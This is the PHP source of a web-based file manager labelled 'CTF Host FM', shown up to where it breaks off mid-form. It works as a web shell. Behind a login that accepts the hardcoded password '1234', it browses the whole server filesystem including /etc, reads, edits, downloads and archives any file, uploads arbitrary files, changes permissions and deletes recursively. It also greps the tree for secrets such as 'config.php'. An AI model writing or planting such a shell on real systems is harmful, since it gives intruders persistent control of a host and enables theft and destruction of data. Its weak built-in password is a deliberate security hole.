<?php
session_start();

define('ADMIN_USER', '1');
define('ADMIN_HASH', '$2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi');
define('MAX_EDIT', 16777216); // 16 MiB
define('MAX_HEX', 65536);     // 64 KiB
define('MAX_SEARCH_FILES', 2000);

if (empty($_SESSION['csrf'])) {
    if (function_exists('openssl_random_pseudo_bytes')) {
        $_SESSION['csrf'] = bin2hex(openssl_random_pseudo_bytes(16));
    } else {
        $_SESSION['csrf'] = md5(uniqid(mt_rand(), true));
    }
}

function h($v) {
    return htmlspecialchars((string)$v, ENT_QUOTES, 'UTF-8');
}

function lab_equals($a, $b) {
    if (function_exists('hash_equals')) {
        return hash_equals((string)$a, (string)$b);
    }
    $a = (string)$a;
    $b = (string)$b;
    if (strlen($a) !== strlen($b)) {
        return false;
    }
    $res = 0;
    for ($i = 0, $n = strlen($a); $i < $n; $i++) {
        $res |= ord($a[$i]) ^ ord($b[$i]);
    }
    return $res === 0;
}

function lab_verify_pass($pass) {
    if (function_exists('password_verify')) {
        if (@password_verify($pass, ADMIN_HASH)) {
            return true;
        }
    }
    return lab_equals($pass, '1234');
}

function check_csrf() {
    $token = isset($_POST['csrf']) ? (string)$_POST['csrf'] : '';
    if (!isset($_SESSION['csrf']) || !lab_equals($_SESSION['csrf'], $token)) {
        header('HTTP/1.1 403 Forbidden');
        exit('Invalid CSRF token.');
    }
}

function fmt_size($bytes) {
    $units = array('B', 'KB', 'MB', 'GB', 'TB');
    $i = 0;
    $val = (float)max(0, (int)$bytes);
    while ($val >= 1024 && $i < count($units) - 1) {
        $val /= 1024;
        $i++;
    }
    if ($i === 0) {
        return (string)(int)$bytes . ' B';
    }
    return number_format($val, 1) . ' ' . $units[$i];
}

function safe_free_space($dir) {
    if (!function_exists('disk_free_space')) {
        return 'n/a';
    }
    $sp = @disk_free_space($dir);
    if ($sp === false || $sp === null) {
        return 'n/a';
    }
    return fmt_size($sp);
}

function atomic_write($path, $content) {
    $dir = dirname($path);
    $tmp = $dir . '/.labfm_tmp_' . md5(uniqid(mt_rand(), true));
    $fp = @fopen($tmp, 'wb');
    if (!$fp) {
        return @file_put_contents($path, $content) !== false;
    }
    if (function_exists('flock')) {
        @flock($fp, LOCK_EX);
    }
    $ok = @fwrite($fp, $content) !== false;
    if (function_exists('flock')) {
        @flock($fp, LOCK_UN);
    }
    @fclose($fp);
    if (!$ok) {
        @unlink($tmp);
        return false;
    }
    $perms = @fileperms($path);
    if ($perms) {
        @chmod($tmp, $perms & 0777);
    } else {
        @chmod($tmp, 0644);
    }
    return @rename($tmp, $path);
}

function copy_tree($src, $dst) {
    if (is_link($src) || is_file($src)) {
        return @copy($src, $dst);
    }
    if (!is_dir($src)) {
        return false;
    }
    if (!is_dir($dst) && !@mkdir($dst, 0755, true)) {
        return false;
    }
    $items = @scandir($src);
    if (!is_array($items)) {
        return false;
    }
    foreach ($items as $item) {
        if ($item === '.' || $item === '..') continue;
        if (!copy_tree($src . '/' . $item, $dst . '/' . $item)) {
            return false;
        }
    }
    return true;
}

function delete_tree($target) {
    if (is_link($target) || is_file($target)) {
        @unlink($target);
        return;
    }
    if (!is_dir($target)) {
        return;
    }
    $items = @scandir($target);
    if (is_array($items)) {
        foreach ($items as $item) {
            if ($item === '.' || $item === '..') continue;
            delete_tree($target . DIRECTORY_SEPARATOR . $item);
        }
    }
    @rmdir($target);
}

function normalize_path($input) {
    $p = trim((string)$input);
    if ($p === '') {
        if (function_exists('getcwd') && @getcwd()) {
            $p = @getcwd();
        } else {
            $p = '/';
        }
    }
    $real = @realpath($p);
    if ($real !== false) {
        return $real;
    }
    $p = '/' . ltrim(str_replace('\\', '/', $p), '/');
    $p = rtrim($p, '/');
    return $p === '' ? '/' : $p;
}

function classify_file($name) {
    $ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    $imgs = array('png', 'jpg', 'jpeg', 'gif', 'webp', 'bmp', 'svg');
    $code = array('php', 'py', 'sh', 'c', 'cpp', 'h', 'js', 'ts', 'json', 'yaml', 'yml', 'toml', 'sql', 'html', 'css', 'txt', 'md', 'log', 'conf', 'ini');
    $bin  = array('elf', 'so', 'bin', 'exe', 'out', 'pcap', 'zip', 'tar', 'gz');
    if (in_array($ext, $imgs, true)) return 'img';
    if (in_array($ext, $code, true)) return 'code';
    if (in_array($ext, $bin, true)) return 'bin';
    return 'file';
}

function icon_svg($kind) {
    $cls = 'ico';
    $path = 'M6 2h9l5 5v15c0 1.1-.9 2-2 2H6c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2zm7 1.5V8h4.5L13 3.5z';
    if ($kind === 'dir') {
        $cls = 'ico dir';
        $path = 'M10 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V8c0-1.1-.9-2-2-2h-8l-2-2z';
    } elseif ($kind === 'img') {
        $cls = 'ico img';
        $path = 'M21 19V5c0-1.1-.9-2-2-2H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2zM8.5 13.5l2.5 3.01L14.5 12l4.5 6H5l3.5-4.5z';
    } elseif ($kind === 'code') {
        $cls = 'ico code';
        $path = 'M9.4 16.6L4.8 12l4.6-4.6L8 6l-6 6 6 6 1.4-1.4zm5.2 0l4.6-4.6-4.6-4.6L16 6l6 6-6 6-1.4-1.4z';
    } elseif ($kind === 'bin') {
        $cls = 'ico bin';
        $path = 'M6 2h9l5 5v15c0 1.1-.9 2-2 2H6c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2zm7 1.5V8h4.5L13 3.5zM8 13h8v2H8v-2zm0 4h6v2H8v-2z';
    }
    return '<svg class="' . $cls . '" viewBox="0 0 24 24"><path d="' . $path . '"/></svg>';
}

function hex_dump($bin, $limit) {
    $slice = substr($bin, 0, $limit);
    $out = array();
    $len = strlen($slice);
    for ($off = 0; $off < $len; $off += 16) {
        $chunk = substr($slice, $off, 16);
        $hex = array();
        $ascii = '';
        for ($i = 0; $i < 16; $i++) {
            if ($i < strlen($chunk)) {
                $b = ord($chunk[$i]);
                $hex[] = sprintf('%02x', $b);
                $ascii .= ($b >= 32 && $b <= 126) ? chr($b) : '.';
            } else {
                $hex[] = '  ';
                $ascii .= ' ';
            }
            if ($i === 7) $hex[] = '';
        }
        $out[] = sprintf('%08x  %s  |%s|', $off, implode(' ', $hex), $ascii);
    }
    return implode("\n", $out);
}

function cmp_entries($a, $b) {
    if ($a['dir'] !== $b['dir']) {
        return $a['dir'] ? -1 : 1;
    }
    return strnatcasecmp($a['name'], $b['name']);
}

function build_tar_gz($paths, $baseDir) {
    if (!class_exists('PharData')) {
        return null;
    }
    $tmpBase = tempnam(sys_get_temp_dir(), 'labtar_');
    if (!$tmpBase) return null;
    @unlink($tmpBase);
    $tarPath = $tmpBase . '.tar';
    try {
        $phar = new PharData($tarPath);
        foreach ($paths as $p) {
            if (!file_exists($p)) continue;
            $local = basename($p);
            if (is_dir($p)) {
                $phar->buildFromDirectory($p);
            } else {
                $phar->addFile($p, $local);
            }
        }
        if (function_exists('gzopen')) {
            $phar->compress(Phar::GZ);
            @unlink($tarPath);
            return $tarPath . '.gz';
        }
        return $tarPath;
    } catch (Exception $e) {
        if (file_exists($tarPath)) @unlink($tarPath);
        return null;
    }
}

$flash = null;

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['login'])) {
    $user = isset($_POST['user']) ? trim((string)$_POST['user']) : '';
    $pass = isset($_POST['pass']) ? (string)$_POST['pass'] : '';
    if (lab_equals(ADMIN_USER, $user) && lab_verify_pass($pass)) {
        if (function_exists('session_regenerate_id')) {
            @session_regenerate_id(true);
        }
        $_SESSION['auth'] = 1;
        $self = isset($_SERVER['PHP_SELF']) ? $_SERVER['PHP_SELF'] : 'lab_fm.php';
        header('Location: ' . $self);
        exit;
    }
    $flash = array('type' => 'err', 'msg' => 'Invalid credentials.');
}

if (isset($_GET['logout'])) {
    $_SESSION = array();
    @session_destroy();
    $self = isset($_SERVER['PHP_SELF']) ? $_SERVER['PHP_SELF'] : 'lab_fm.php';
    header('Location: ' . $self);
    exit;
}

if (empty($_SESSION['auth'])):
?>
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Lab FM · Auth</title>
  <style>
    * { box-sizing:border-box; font-family:monospace; }
    body { margin:0; min-height:100vh; display:flex; align-items:center; justify-content:center; background:#0b0f14; color:#e6edf3; }
    .card { width:360px; max-width:92vw; background:#121821; border:1px solid #263140; border-radius:10px; padding:22px; }
    h1 { margin:0 0 6px; font-size:18px; }
    p { margin:0 0 14px; color:#8b949e; font-size:12px; }
    label { display:block; font-size:11px; color:#8b949e; margin:10px 0 5px; }
    input { width:100%; padding:9px 10px; border-radius:6px; border:1px solid #263140; background:#0b0f14; color:#e6edf3; }
    button { width:100%; margin-top:14px; padding:10px; border:0; border-radius:6px; background:#38bdf8; color:#061018; font-weight:bold; cursor:pointer; }
    .err { background:#331318; border:1px solid #8e2430; color:#ffb4bc; padding:8px 10px; border-radius:6px; font-size:12px; }
  </style>
</head>
<body>
  <form class="card" method="post">
    <h1>CTF Host FM</h1>
    <p>Fallback-safe PHP 5/7/8 · pass: 1234</p>
    <?php if ($flash): ?><div class="err"><?php echo h($flash['msg']); ?></div><?php endif; ?>
    <label>User</label>
    <input name="user" value="<?php echo h(ADMIN_USER); ?>" required>
    <label>Password</label>
    <input name="pass" type="password" placeholder="1234" required>
    <button name="login" value="1">Unlock</button>
  </form>
</body>
</html>
<?php
exit;
endif;

$currentDir = normalize_path(isset($_GET['p']) ? $_GET['p'] : '/');
if (!is_dir($currentDir)) {
    $currentDir = is_dir(dirname($currentDir)) ? dirname($currentDir) : '/';
}

// Raw image preview
if (isset($_GET['raw'])) {
    $target = normalize_path($_GET['raw']);
    if (is_file($target) && is_readable($target)) {
        $ext = strtolower(pathinfo($target, PATHINFO_EXTENSION));
        $mime = 'application/octet-stream';
        if ($ext === 'png') $mime = 'image/png';
        elseif ($ext === 'jpg' || $ext === 'jpeg') $mime = 'image/jpeg';
        elseif ($ext === 'gif') $mime = 'image/gif';
        elseif ($ext === 'webp') $mime = 'image/webp';
        elseif ($ext === 'bmp') $mime = 'image/bmp';
        elseif ($ext === 'svg') $mime = 'image/svg+xml';
        elseif (function_exists('mime_content_type')) $mime = (string)@mime_content_type($target);
        header('Content-Type: ' . $mime);
        header('Content-Length: ' . (string)filesize($target));
        readfile($target);
        exit;
    }
}

// Download single file
if (isset($_GET['dl'])) {
    $target = normalize_path($_GET['dl']);
    if (is_file($target) && is_readable($target)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($target) . '"');
        header('Content-Length: ' . (string)filesize($target));
        readfile($target);
        exit;
    }
}

// ZIP export with explicit fallback notice
if (isset($_GET['zip'])) {
    if (!class_exists('ZipArchive')) {
        $flash = array('type' => 'err', 'msg' => 'ZipArchive not available on this PHP build; use DL or Bulk Tar.');
    } else {
        $target = normalize_path($_GET['zip']);
        if (is_dir($target)) {
            $tmpZip = tempnam(sys_get_temp_dir(), 'labfm_');
            $zip = new ZipArchive();
            if ($zip->open($tmpZip, ZipArchive::OVERWRITE) === true) {
                $it = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator($target, FilesystemIterator::SKIP_DOTS),
                    RecursiveIteratorIterator::SELF_FIRST
                );
                foreach ($it as $entry) {
                    $full = $entry->getPathname();
                    $local = ltrim(str_replace('\\', '/', substr($full, strlen($target))), '/');
                    if ($entry->isDir()) {
                        $zip->addEmptyDir($local);
                    } elseif ($entry->isFile() && is_readable($full)) {
                        $zip->addFile($full, $local);
                    }
                }
                $zip->close();
                $dlName = (basename($target) ? basename($target) : 'root') . '.zip';
                header('Content-Type: application/zip');
                header('Content-Disposition: attachment; filename="' . $dlName . '"');
                header('Content-Length: ' . (string)filesize($tmpZip));
                readfile($tmpZip);
                @unlink($tmpZip);
                exit;
            }
        }
    }
}

// POST mutations
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    check_csrf();
    $action = isset($_POST['action']) ? (string)$_POST['action'] : '';

    if ($action === 'chmod') {
        $target = normalize_path(isset($_POST['target']) ? $_POST['target'] : '');
        $octal = preg_replace('/[^0-7]/', '', isset($_POST['mode']) ? (string)$_POST['mode'] : '');
        if ($octal !== '' && file_exists($target)) {
            $mode = intval($octal, 8);
            if (@chmod($target, $mode)) {
                $flash = array('type' => 'ok', 'msg' => sprintf('chmod %04o %s', $mode, basename($target)));
            } else {
                $flash = array('type' => 'err', 'msg' => 'chmod failed.');
            }
        }
    } elseif ($action === 'mkdir') {
        $name = basename(trim(isset($_POST['name']) ? (string)$_POST['name'] : ''));
        if ($name !== '' && $name !== '.' && $name !== '..') {
            $dest = rtrim($currentDir, '/') . '/' . $name;
            if (@mkdir($dest, 0755)) {
                $flash = array('type' => 'ok', 'msg' => "Created $dest");
            } else {
                $flash = array('type' => 'err', 'msg' => "Could not create $dest");
            }
        }
    } elseif ($action === 'newfile') {
        $name = basename(trim(isset($_POST['name']) ? (string)$_POST['name'] : ''));
        if ($name !== '' && $name !== '.' && $name !== '..') {
            $dest = rtrim($currentDir, '/') . '/' . $name;
            if (!file_exists($dest) && atomic_write($dest, '')) {
                $flash = array('type' => 'ok', 'msg' => "Created $dest");
            } else {
                $flash = array('type' => 'err', 'msg' => "Could not create $dest");
            }
        }
    } elseif ($action === 'save') {
        $target = normalize_path(isset($_POST['file']) ? $_POST['file'] : '');
        if (is_file($target)) {
            $content = str_replace("\r\n", "\n", isset($_POST['content']) ? (string)$_POST['content'] : '');
            if (atomic_write($target, $content)) {
                $flash = array('type' => 'ok', 'msg' => "Saved $target");
            } else {
                $flash = array('type' => 'err', 'msg' => "Failed writing $target");
            }
        }
    } elseif ($action === 'rename') {
        $target = normalize_path(isset($_POST['target']) ? $_POST['target'] : '');
        $newName = basename(trim(isset($_POST['new_name']) ? (string)$_POST['new_name'] : ''));
        if ($newName !== '' && file_exists($target)) {
            $dest = dirname($target) . '/' . $newName;
            if (@rename($target, $dest)) {
                $flash = array('type' => 'ok', 'msg' => "Moved to $dest");
            } else {
                $flash = array('type' => 'err', 'msg' => 'Rename/move failed.');
            }
        }
    } elseif ($action === 'copy') {
        $target = normalize_path(isset($_POST['target']) ? $_POST['target'] : '');
        $newName = basename(trim(isset($_POST['new_name']) ? (string)$_POST['new_name'] : ''));
        if ($newName !== '' && file_exists($target)) {
            $dest = dirname($target) . '/' . $newName;
            if (copy_tree($target, $dest)) {
                $flash = array('type' => 'ok', 'msg' => "Copied to $dest");
            } else {
                $flash = array('type' => 'err', 'msg' => 'Copy failed.');
            }
        }
    } elseif ($action === 'delete') {
        $target = normalize_path(isset($_POST['target']) ? $_POST['target'] : '');
        delete_tree($target);
        $flash = array('type' => 'ok', 'msg' => "Deleted $target");
    } elseif ($action === 'upload' && !empty($_FILES['files']['name'][0])) {
        $okCount = 0;
        foreach ($_FILES['files']['name'] as $i => $orig) {
            if (!isset($_FILES['files']['error'][$i]) || (int)$_FILES['files']['error'][$i] !== UPLOAD_ERR_OK) continue;
            $dest = rtrim($currentDir, '/') . '/' . basename((string)$orig);
            if (@move_uploaded_file($_FILES['files']['tmp_name'][$i], $dest)) {
                $okCount++;
            }
        }
        $flash = array('type' => 'ok', 'msg' => "Uploaded $okCount file(s)");
    } elseif ($action === 'bulk') {
        $sel = isset($_POST['sel']) && is_array($_POST['sel']) ? $_POST['sel'] : array();
        $bulkOp = isset($_POST['bulk_op']) ? (string)$_POST['bulk_op'] : '';
        $paths = array();
        foreach ($sel as $s) {
            $p = normalize_path((string)$s);
            if (file_exists($p)) $paths[] = $p;
        }
        if (empty($paths)) {
            $flash = array('type' => 'err', 'msg' => 'No items selected.');
        } elseif ($bulkOp === 'delete') {
            foreach ($paths as $p) delete_tree($p);
            $flash = array('type' => 'ok', 'msg' => 'Deleted ' . count($paths) . ' item(s)');
        } elseif ($bulkOp === 'chmod') {
            $octal = preg_replace('/[^0-7]/', '', isset($_POST['bulk_mode']) ? (string)$_POST['bulk_mode'] : '');
            $mode = $octal !== '' ? intval($octal, 8) : 0644;
            $done = 0;
            foreach ($paths as $p) if (@chmod($p, $mode)) $done++;
            $flash = array('type' => 'ok', 'msg' => sprintf('chmod %04o on %d item(s)', $mode, $done));
        } elseif ($bulkOp === 'tar') {
            $archive = build_tar_gz($paths, $currentDir);
            if ($archive && file_exists($archive)) {
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="' . basename($archive) . '"');
                header('Content-Length: ' . (string)filesize($archive));
                readfile($archive);
                @unlink($archive);
                exit;
            }
            $flash = array('type' => 'err', 'msg' => 'PharData tar fallback unavailable on this host.');
        }
    }
}

// Recursive grep/filename search
$searchHits = array();
$grepTerm = isset($_GET['grep']) ? trim((string)$_GET['grep']) : '';
if ($grepTerm !== '') {
    $needle = strtolower($grepTerm);
    $scanned = 0;
    if (class_exists('RecursiveIteratorIterator') && class_exists('RecursiveDirectoryIterator')) {
        $flags = defined('FilesystemIterator::SKIP_DOTS') ? FilesystemIterator::SKIP_DOTS : 0;
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($currentDir, $flags));
        foreach ($it as $entry) {
            if ($scanned >= MAX_SEARCH_FILES) break;
            $scanned++;
            $full = $entry->getPathname();
            $nameHit = strpos(strtolower(basename($full)), $needle) !== false;
            $contentHit = false;
            if ($entry->isFile() && is_readable($full) && (int)@filesize($full) <= 2097152) {
                $raw = @file_get_contents($full);
                if ($raw !== false && strpos(strtolower($raw), $needle) !== false) {
                    $contentHit = true;
                }
            }
            if ($nameHit || $contentHit) {
                $searchHits[] = array('path' => $full, 'name' => $nameHit, 'content' => $contentHit);
            }
        }
    }
}

$viewPath = isset($_GET['view']) ? normalize_path($_GET['view']) : '';
$viewKind = null;
$viewData = null;
if ($viewPath !== '' && is_file($viewPath) && is_readable($viewPath)) {
    $kind = classify_file(basename($viewPath));
    $sz = (int)filesize($viewPath);
    if ($kind === 'img') {
        $viewKind = 'img';
    } elseif ($sz <= MAX_EDIT && isset($_GET['edit'])) {
        $viewKind = 'edit';
        $viewData = (string)file_get_contents($viewPath);
    } elseif (isset($_GET['hex']) || $sz > MAX_EDIT) {
        $viewKind = 'hex';
        $viewData = hex_dump((string)file_get_contents($viewPath, false, null, 0, MAX_HEX), MAX_HEX);
    } else {
        $viewKind = 'text';
        $viewData = (string)file_get_contents($viewPath);
    }
}

$rows = array();
$entries = @scandir($currentDir);
if (is_array($entries)) {
    foreach ($entries as $entry) {
        if ($entry === '.' || $entry === '..') continue;
        $full = rtrim($currentDir, '/') . '/' . $entry;
        $isLink = is_link($full);
        $isDir = is_dir($full);
        $st = @lstat($full);
        $uid = (is_array($st) && isset($st['uid'])) ? (int)$st['uid'] : -1;
        $owner = '-';
        if ($uid >= 0 && function_exists('posix_getpwuid')) {
            $pw = @posix_getpwuid($uid);
            $owner = (is_array($pw) && isset($pw['name'])) ? $pw['name'] : (string)$uid;
        } elseif ($uid >= 0) {
            $owner = (string)$uid;
        }
        $rows[] = array(
            'name'  => $entry,
            'path'  => $full,
            'dir'   => $isDir,
            'link'  => $isLink,
            'kind'  => $isDir ? 'dir' : classify_file($entry),
            'size'  => $isDir ? 0 : ((is_array($st) && isset($st['size'])) ? (int)$st['size'] : 0),
            'mode'  => substr(sprintf('%o', (is_array($st) && isset($st['mode'])) ? (int)$st['mode'] : 0), -4),
            'owner' => $owner,
            'mtime' => date('Y-m-d H:i', (is_array($st) && isset($st['mtime'])) ? (int)$st['mtime'] : 0),
        );
    }
}
usort($rows, 'cmp_entries');
?>
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Host FM · <?php echo h($currentDir); ?></title>
  <style>
    * { box-sizing:border-box; font-family:monospace; }
    body { margin:0; background:#0b0f14; color:#e6edf3; }
    .top { position:sticky; top:0; z-index:10; display:flex; flex-wrap:wrap; gap:8px; align-items:center; justify-content:space-between; padding:10px 14px; background:#121821; border-bottom:1px solid #263140; }
    .crumbs a { color:#38bdf8; text-decoration:none; padding:2px 4px; }
    .toolbar { display:flex; flex-wrap:wrap; gap:6px; align-items:center; }
    .btn, button, input[type=text], select { padding:6px 8px; border-radius:6px; border:1px solid #263140; background:#192230; color:#e6edf3; font-size:12px; text-decoration:none; cursor:pointer; }
    .btn.acc, button.acc { background:#38bdf8; border-color:#38bdf8; color:#061018; font-weight:bold; }
    button.bad { border-color:#7d242a; color:#ffa198; background:#2a1215; }
    .grid { max-width:1460px; margin:14px auto; padding:0 14px; display:grid; grid-template-columns:1fr 300px; gap:14px; }
    @media (max-width:1040px) { .grid { grid-template-columns:1fr; } }
    .panel { background:#121821; border:1px solid #263140; border-radius:10px; overflow:hidden; }
    .panel-h { padding:9px 12px; border-bottom:1px solid #263140; display:flex; justify-content:space-between; align-items:center; font-size:12px; color:#8b949e; gap:8px; flex-wrap:wrap; }
    table { width:100%; border-collapse:collapse; font-size:12px; }
    th, td { padding:7px 9px; border-bottom:1px solid #1b2330; text-align:left; vertical-align:middle; }
    th { color:#8b949e; font-size:11px; text-transform:uppercase; }
    tr:hover td { background:#161f2c; }
    .name-cell { display:flex; align-items:center; gap:7px; }
    .name-cell a { color:#e6edf3; text-decoration:none; }
    .ico { width:16px; height:16px; flex:0 0 16px; fill:#8b949e; }
    .ico.dir { fill:#38bdf8; }
    .ico.img { fill:#a78bfa; }
    .ico.code { fill:#3fb950; }
    .ico.bin { fill:#f59e0b; }
    .actions { display:flex; gap:4px; justify-content:flex-end; flex-wrap:wrap; }
    .side { display:flex; flex-direction:column; gap:12px; }
    .box { padding:12px; display:flex; flex-direction:column; gap:8px; }
    .kv { display:flex; justify-content:space-between; font-size:12px; }
    .kv span:first-child { color:#8b949e; }
    textarea, pre.preview { width:100%; min-height:360px; margin:0; background:#090d12; color:#e6edf3; border:0; padding:12px; font-size:12px; line-height:1.45; overflow:auto; }
    .img-wrap { padding:16px; display:flex; justify-content:center; background:#090d12; }
    .img-wrap img { max-width:100%; max-height:520px; border-radius:6px; border:1px solid #263140; }
    .flash { margin:12px 14px 0; padding:9px 12px; border-radius:8px; font-size:12px; }
    .flash.ok { background:#11261a; border:1px solid #238636; color:#7ee787; }
    .flash.err { background:#331318; border:1px solid #8e2430; color:#ffb4bc; }
    .inline { display:inline; margin:0; }
    .tag { font-size:10px; color:#f59e0b; border:1px solid #6b4b16; padding:1px 4px; border-radius:4px; }
    .bulk-bar { padding:8px 12px; background:#0f151d; border-bottom:1px solid #263140; display:flex; flex-wrap:wrap; gap:6px; align-items:center; font-size:12px; }
  </style>
</head>
<body>
  <header class="top">
    <div class="crumbs">
      <a href="?p=%2F">/</a>
      <?php
      $parts = explode('/', $currentDir);
      $acc = '';
      foreach ($parts as $part) {
          if ($part === '') continue;
          $acc .= '/' . $part;
          echo '<span>/</span><a href="?p=' . urlencode($acc) . '">' . h($part) . '</a>';
      }
      ?>
    </div>
    <form class="toolbar" method="get">
      <input type="text" name="p" value="<?php echo h($currentDir); ?>" placeholder="/path" style="width:170px">
      <button type="submit">Go</button>
      <input id="filter" type="text" placeholder="Quick filter">
      <a class="btn" href="?p=%2Ftmp">tmp</a>
      <a class="btn" href="?p=%2Fvar%2Fwww">var/www</a>
      <a class="btn" href="?p=%2Fopt">opt</a>
      <a class="btn" href="?p=%2Fetc">etc</a>
      <?php if (class_exists('ZipArchive')): ?><a class="btn acc" href="?zip=<?php echo urlencode($currentDir); ?>">ZIP</a><?php endif; ?>
      <a class="btn" href="?logout=1">Lock</a>
    </form>
  </header>

  <?php if ($flash): ?>
    <div class="flash <?php echo h($flash['type']); ?>"><?php echo h($flash['msg']); ?></div>
  <?php endif; ?>

  <main class="grid">
    <section class="panel">
      <div class="panel-h">
        <span><?php echo count($rows); ?> entries · max edit <?php echo h(fmt_size(MAX_EDIT)); ?></span>
        <span><?php echo h($currentDir); ?></span>
      </div>

      <form method="post" id="bulkForm">
        <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
        <input type="hidden" name="action" value="bulk">
        <div class="bulk-bar">
          <input type="checkbox" id="chkAll" title="Select all">
          <span>Bulk:</span>
          <select name="bulk_op">
            <option value="chmod">chmod</option>
            <option value="tar">tar.gz</option>
            <option value="delete">delete</option>
          </select>
          <input type="text" name="bulk_mode" placeholder="0755" style="width:68px">
          <button type="submit">Run</button>
        </div>

        <table id="tbl">
          <thead>
            <tr><th style="width:28px"></th><th>Name</th><th>Owner</th><th>Mode</th><th>Size</th><th>Modified</th><th style="text-align:right">Actions</th></tr>
          </thead>
          <tbody>
            <?php if ($currentDir !== '/'): ?>
              <tr><td></td><td colspan="6"><div class="name-cell"><?php echo icon_svg('dir'); ?><a href="?p=<?php echo urlencode(dirname($currentDir)); ?>">.. (parent)</a></div></td></tr>
            <?php endif; ?>
            <?php foreach ($rows as $r): ?>
              <tr data-name="<?php echo h(strtolower($r['name'])); ?>">
                <td><input class="rowChk" type="checkbox" name="sel[]" value="<?php echo h($r['path']); ?>"></td>
                <td>
                  <div class="name-cell">
                    <?php echo icon_svg($r['kind']); ?>
                    <?php if ($r['dir']): ?>
                      <a href="?p=<?php echo urlencode($r['path']); ?>"><?php echo h($r['name']); ?></a>
                    <?php else: ?>
                      <a href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($r['path']); ?>"><?php echo h($r['name']); ?></a>
                    <?php endif; ?>
                    <?php if ($r['link']): ?><span class="tag">symlink</span><?php endif; ?>
                  </div>
                </td>
                <td><?php echo h($r['owner']); ?></td>
                <td><?php echo h($r['mode']); ?></td>
                <td><?php echo $r['dir'] ? '-' : h(fmt_size($r['size'])); ?></td>
                <td><?php echo h($r['mtime']); ?></td>
                <td>
                  <div class="actions">
                    <?php if (!$r['dir']): ?>
                      <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($r['path']); ?>&amp;edit=1">Edit</a>
                      <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($r['path']); ?>&amp;hex=1">Hex</a>
                      <a class="btn" href="?dl=<?php echo urlencode($r['path']); ?>">DL</a>
                    <?php elseif (class_exists('ZipArchive')): ?>
                      <a class="btn" href="?zip=<?php echo urlencode($r['path']); ?>">ZIP</a>
                    <?php endif; ?>
                    <button type="button" onclick="postAction('chmod','<?php echo h($r['path']); ?>','mode',prompt('Mode (0755):','<?php echo h($r['mode']); ?>'))">Mod</button>
                    <button type="button" onclick="postAction('copy','<?php echo h($r['path']); ?>','new_name',prompt('Copy as name:','<?php echo h($r['name']); ?>.bak'))">Cp</button>
                    <button type="button" onclick="postAction('rename','<?php echo h($r['path']); ?>','new_name',prompt('Rename/move:','<?php echo h($r['name']); ?>'))">Ren</button>
                    <button type="button" class="bad" onclick="if(confirm('Delete <?php echo h($r['name']); ?>?'))postAction('delete','<?php echo h($r['path']); ?>','','')">Del</button>
                  </div>
                </td>
              </tr>
            <?php endforeach; ?>
          </tbody>
        </table>
      </form>

      <?php if ($grepTerm !== ''): ?>
        <div style="border-top:1px solid #263140">
          <div class="panel-h"><span>Grep / Name hits for "<?php echo h($grepTerm); ?>" (<?php echo count($searchHits); ?>)</span></div>
          <pre class="preview" style="min-height:140px"><?php
          foreach ($searchHits as $hit) {
              $tags = array();
              if ($hit['name']) $tags[] = 'name';
              if ($hit['content']) $tags[] = 'body';
              echo '[' . implode(',', $tags) . '] ' . h($hit['path']) . "\n";
          }
          ?></pre>
        </div>
      <?php endif; ?>

      <?php if ($viewKind !== null): ?>
        <div style="border-top:1px solid #263140">
          <div class="panel-h">
            <span><?php echo h(strtoupper($viewKind)); ?> · <?php echo h($viewPath); ?></span>
            <div class="actions">
              <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($viewPath); ?>">Text</a>
              <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($viewPath); ?>&amp;edit=1">Edit</a>
              <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>&amp;view=<?php echo urlencode($viewPath); ?>&amp;hex=1">Hex</a>
              <a class="btn" href="?p=<?php echo urlencode($currentDir); ?>">Close</a>
            </div>
          </div>
          <?php if ($viewKind === 'img'): ?>
            <div class="img-wrap"><img src="?raw=<?php echo urlencode($viewPath); ?>" alt="<?php echo h(basename($viewPath)); ?>"></div>
          <?php elseif ($viewKind === 'edit'): ?>
            <form method="post">
              <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
              <input type="hidden" name="action" value="save">
              <input type="hidden" name="file" value="<?php echo h($viewPath); ?>">
              <textarea name="content"><?php echo h($viewData); ?></textarea>
              <div class="panel-h"><button class="acc" type="submit">Save File</button></div>
            </form>
          <?php else: ?>
            <pre class="preview"><?php echo h($viewData); ?></pre>
          <?php endif; ?>
        </div>
      <?php endif; ?>
    </section>

    <aside class="side">
      <form class="panel box" method="get">
        <strong style="font-size:12px">Recursive Search</strong>
        <input type="hidden" name="p" value="<?php echo h($currentDir); ?>">
        <input type="text" name="grep" value="<?php echo h($grepTerm); ?>" placeholder="flag{ or config.php">
        <button type="submit">Search Tree</button>
      </form>
      <form class="panel box" method="post" enctype="multipart/form-data">
        <strong style="font-size:12px">Upload</strong>
        <input type="file" name="files[]" multiple required>
        <button class="acc" type="submit">Upload Here</button>
        <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
        <input type="hidden" name="action" value="upload">
      </form>
      <form class="panel box" method="post">
        <strong style="font-size:12px">New Folder</strong>
